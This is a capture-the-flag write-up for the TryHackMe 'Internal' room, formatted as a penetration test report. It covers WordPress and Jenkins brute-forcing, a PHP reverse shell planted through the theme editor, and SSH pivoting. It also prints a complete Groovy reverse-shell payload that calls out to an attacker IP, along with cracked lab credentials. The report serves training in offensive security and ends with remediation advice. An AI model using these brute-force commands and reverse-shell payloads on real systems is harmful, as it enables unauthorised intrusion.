# 🛡️ TryHackMe: Internal — Penetration Testing Write-Up

![Room Banner](PoC/222b3e855f88a482c1267748f76f90e0.jpeg)


## 📋 Room Information
- **Platform:** TryHackMe
- **Room Name:** Internal
- **Difficulty:** Hard
- **Category / Domain:** Penetration Testing / Web Exploitation / Privilege Escalation
- **Author:** MD.SYFUL HAQUE
- **Tools Used:** Nmap, Gobuster, WPScan, Hydra, SSH (Port Forwarding), Netcat, LinPEAS
---


## 📋 Executive Summary

This report documents a black-box penetration test conducted against the **Internal** virtual environment (`internal.thm`). The objective was to identify security weaknesses across external, web application, and internal network surfaces, demonstrate impact by capturing `user.txt` and `root.txt`, and provide actionable remediation steps.

### Key Attack Path
1. **Web Enumeration:** Discovered a hidden WordPress installation under `/blog`.
2. **Initial Foothold:** Brute-forced the WordPress `admin` account and injected a PHP reverse shell via the Theme Editor.
3. **Lateral Movement:** Located plaintext user credentials in `/opt/wp-save.txt` to pivot to the `aubreanna` user.
4. **Internal Pivoting:** Discovered an internal Jenkins instance (`172.17.0.2:8080`) and exposed it via SSH local port forwarding.
5. **Privilege Escalation:** Brute-forced the Jenkins login, executed a Groovy reverse shell inside the Docker container, and extracted host `root` credentials from `/opt/note.txt`.

---

## 🎯 Scope & Rules of Engagement

* **Target Domain:** `internal.thm`
* **Assessment Type:** Black-Box Penetration Test
* **Primary Objectives:** Capture `user.txt` and `root.txt`
* **Host Configuration:**
  ```bash
  echo "10.48.151.143 internal.thm" | sudo tee -a /etc/hosts
  ```
#### 📸 Proof of Concept (PoC):

 ![Host Configuration](./PoC/Screenshot_19.png)

*Figure 1.0: Modifying and verifying `/etc/hosts` to map the target IP address `10.49.167.94` to the local domain `internal.thm` for virtual host resolution.*


---

## 🔍 1. Reconnaissance & Enumeration

### Port Scanning
An initial Nmap scan was performed to identify open ports and running services:

```bash
nmap -sS -sV -sC -vv -T5 10.48.151.143 -oN scan.txt -A
```
**Output**

>22/tcp open  ssh  syn-ack ttl 62 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)

>80/tcp open  http    syn-ack ttl 62 Apache httpd 2.4.29 ((Ubuntu))


#### 📸 Proof of Concept (PoC):

 ![Nmap Scan](./PoC/Screenshot_2.png)
 ![Nmap Scan](./PoC/Screenshot_3.png)

*Figure 1.1: Aggressive Nmap service and version scan against `10.48.151.143`, identifying open ports `22/tcp` (OpenSSH 7.6p1) and `80/tcp` (Apache httpd 2.4.29).*


### Web Directory Enumeration
Navigating to `http://internal.thm` displayed the default Apache2 Ubuntu page. Directory fuzzing with `gobuster` revealed hidden paths:

```bash
http://internal.thm/
```
```bash
gobuster dir -u http://internal.thm -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt
```

* **`/blog`** — WordPress CMS installation
* **`/phpmyadmin`** — phpMyAdmin login portal


---

#### 📸 Proof of Concept (PoC):

![Web Directory Enumeration](./PoC/Screenshot_18.png)

*Figure 1.2: Navigating to `http://10.49.167.94` in the browser confirms an active web server hosting the default Apache2 Ubuntu landing page over unencrypted HTTP.*

![Gobuster Directory Enumeration](./PoC/Screenshot_4.png)
![Gobuster Directory Enumeration](./PoC/Screenshot_5.png)

*Figure 1.3: Directory brute-forcing results from `gobuster` against `http://internal.thm`, confirming the presence of `/blog` (Status: 301) and `/phpmyadmin` (Status: 301).*



## 🌐 2. Web Application Exploitation (Initial Foothold)

### WordPress User & Password Enumeration
Using `wpscan` against `http://internal.thm/blog`, the valid username `admin` was identified, followed by a dictionary attack using `rockyou.txt`:

Users Enumeration

```bash
wpscan --url http://internal.thm/blog -e u
```

Password Brute-Force

```bash
wpscan --url http://internal.thm/blog -U admin -P /usr/share/wordlists/rockyou.txt
```

* **Discovered Credentials:** `admin : my2boys`



#### 📸 Proof of Concept (PoC):

![Users Enumeration](./PoC/Screenshot_20.png)
![Users Enumeration](./PoC/Screenshot_21.png)

*Figure 2.1: Executing `wpscan --url http://internal.thm -e u` to enumerate WordPress users, identifying the valid username `admin`.*


![Password Brute-Force](./PoC/Screenshot_22.png)
![Password Brute-Force](./PoC/Screenshot_23.png)

*Figure 2.2: Performing a dictionary brute-force attack using `wpscan` with `rockyou.txt` against `http://internal.thm/blog`, successfully recovering the credentials `admin:my2boys`.*


####  WordPress Login Portal Discovery

Upon enumerating the `/blog` directory, the administrative authentication endpoint was identified at `/blog/wp-login.php`. Navigating to this URL confirms a publicly accessible WordPress login portal, which serves as a potential attack vector for credential brute-forcing or username enumeration.

```bash
http://internal.thm/blog/wp-login.php
```
or
```bash
http://1internal.thm/blog/wp-admin
```

#### 📸 Proof of Concept (PoC):

![WordPress Login Page](./PoC/Screenshot_24.png)

*Figure X: Accessing `http://internal.thm` in the browser confirms an exposed WordPress administrative login portal.*





### Exploitation: Reverse Shell via WordPress Theme Editor

After Admin page Login
**Target URL:** `http://internal.thm`  
**Modified File:** `404.php` (`Twenty Seventeen` Theme)  

#### Steps to Reproduce:

```bash
1. From the authenticated WordPress Admin Dashboard, navigate to **Appearance** > **Theme Editor** in the left-hand menu.
2. Confirm that the active theme (**Twenty Seventeen**) is selected in the top-right dropdown menu.
3. Under the **Theme Files** sidebar on the right, select **404 Template (`404.php`)** to open it in the code editor.
4. Replace the default PHP code inside `404.php` with a PHP reverse shell script (configured with the attacker's listener IP and port) and click **Update File** to save the payload.
5. Start a Netcat listener on the attacking machine (`nc -lvnp <PORT>`) and trigger the payload by browsing to `http://internal.thm` (or any non-existent URL under `/blog/`).
```

#### Impact:
`Unrestricted file editing privileges within the WordPress administrative panel allow an attacker to execute arbitrary PHP code on the underlying server, resulting in a reverse shell connection as the web server user (`www-data`).`


 Start a Netcat listener on the attacking machine

```bash
nc -lvnp 1234
```

Trigger the payload by visiting the modified template URL directly

```bash
http://internal.thm/blog/wp-content/themes/twentyseventeen/404.php
```

 Shell access was obtained as `www-data`, and the shell was stabilized using Python:


Once the reverse shell connects as `www-data`, stabilize the interactive TTY shell using Python

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---

#### 📸 Proof of Concept (PoC):

![Figure X: Successful WordPress Administrative Login & Email Verification Bypass](./PoC/Screenshot_25.png)

*Figure X: Successful administrative authentication on `internal.thm/blog/` displaying the post-login email verification prompt.*


![Figure X: Injecting PHP Reverse Shell Payload into WordPress 404.php Template](./PoC/Screenshot_8.png)

*Figure X: Modifying the `404.php` template within the WordPress Theme Editor to inject a PHP reverse shell payload.*





## 🔄 3. Lateral Movement (`www-data` ➔ `aubreanna`)

During manual filesystem enumeration, a leftover text file was found inside `/opt`:

* **Discovered Credentials:** `aubreanna : bubb13guM!@#123`

```bash
cd /opt
ls -la
cat wp-save.txt
```
```bash
su aubreanna
Password:
```
```bash
cd /home
ls -la
cd aubreanna
ls -la
cat user.txt
```
Use SSH
```bash
ssh aubreanna@internal.thm
Password:
cd /home
ls -la
cat user.txt
```

* **User Flag:** `THM{int3rna1********}`

Using these credentials, an SSH session was established as `aubreanna`, granting access to the first flag:





## 🚇 4. Internal Enumeration & Pivoting

Checking network interfaces and active connections revealed an internal Docker subnet (`172.17.0.0/16`) with an internal service listening on `172.17.0.2:8080`:

```bash
ip a
ss -tulpn
```

To interact with the internal web service from the attacker machine, an SSH local port forward was created:

```bash
ssh -L 8080:172.17.0.2:8080 aubreanna@internal.thm
```

Navigating to `http://127.0.0.1:8080` in a local browser revealed a **Jenkins** login dashboard.


## 🚀 5. Privilege Escalation (Container ➔ Host `root`)

### Jenkins Exploitation
1. Brute-forced the Jenkins `admin` login using `hydra` / Burp Suite Intruder with `rockyou.txt`:
   ```bash
   hydra -l admin -P /usr/share/wordlists/rockyou.txt 127.0.0.1 -s 8080 http-post-form "/j_acegi_security_check:j_username=^USER^&j_password=^PASS^:Invalid username or password"
   ```
   * **Discovered Credentials:** `admin : spongebob`
2. Navigated to **Manage Jenkins > Script Console** (`/script`).
3. Executed a Groovy reverse shell payload to gain access to the Jenkins Docker container:

```groovy
String host="192.168.128.231";
int port=5555;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

After Getting Shell
```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```


### Host Root Compromise
Enumerating `/opt` inside the Jenkins container uncovered another plaintext credential file:

```bash
cd /opt
ls -la
cat note.txt
```

* **Discovered Credentials:** `root : tr0ub13guM!@#123`

Using the recovered password, an SSH connection was established directly to the host as `root`:

```bash
ssh root@internal.thm
cd /root
ls -la
cat root.txt
```

* **Root Flag:** `THM{d0ck3r_d************}`




## 🛠️ Remediation Recommendations

| Vulnerability | Risk Level | Remediation |
| :--- | :--- | :--- |
| **Weak Credentials & No Brute-Force Protection** | High | Enforce strong password policies across WordPress and Jenkins. Implement rate-limiting, account lockout mechanisms, or multi-factor authentication (MFA). |
| **WordPress Theme Editor Enabled** | Medium | Disable file editing within the WordPress dashboard by adding `define('DISALLOW_FILE_EDIT', true);` to `wp-config.php`. |
| **Plaintext Credentials Stored on Disk** | Critical | Remove sensitive files (`/opt/wp-save.txt`, `/opt/note.txt`) immediately. Use a dedicated secrets manager or environment variables with restricted permissions. |
| **Over-Privileged SSH Access** | High | Disable direct `root` login over SSH (`PermitRootLogin no` in `/etc/ssh/sshd_config`) and enforce key-based authentication. |

---


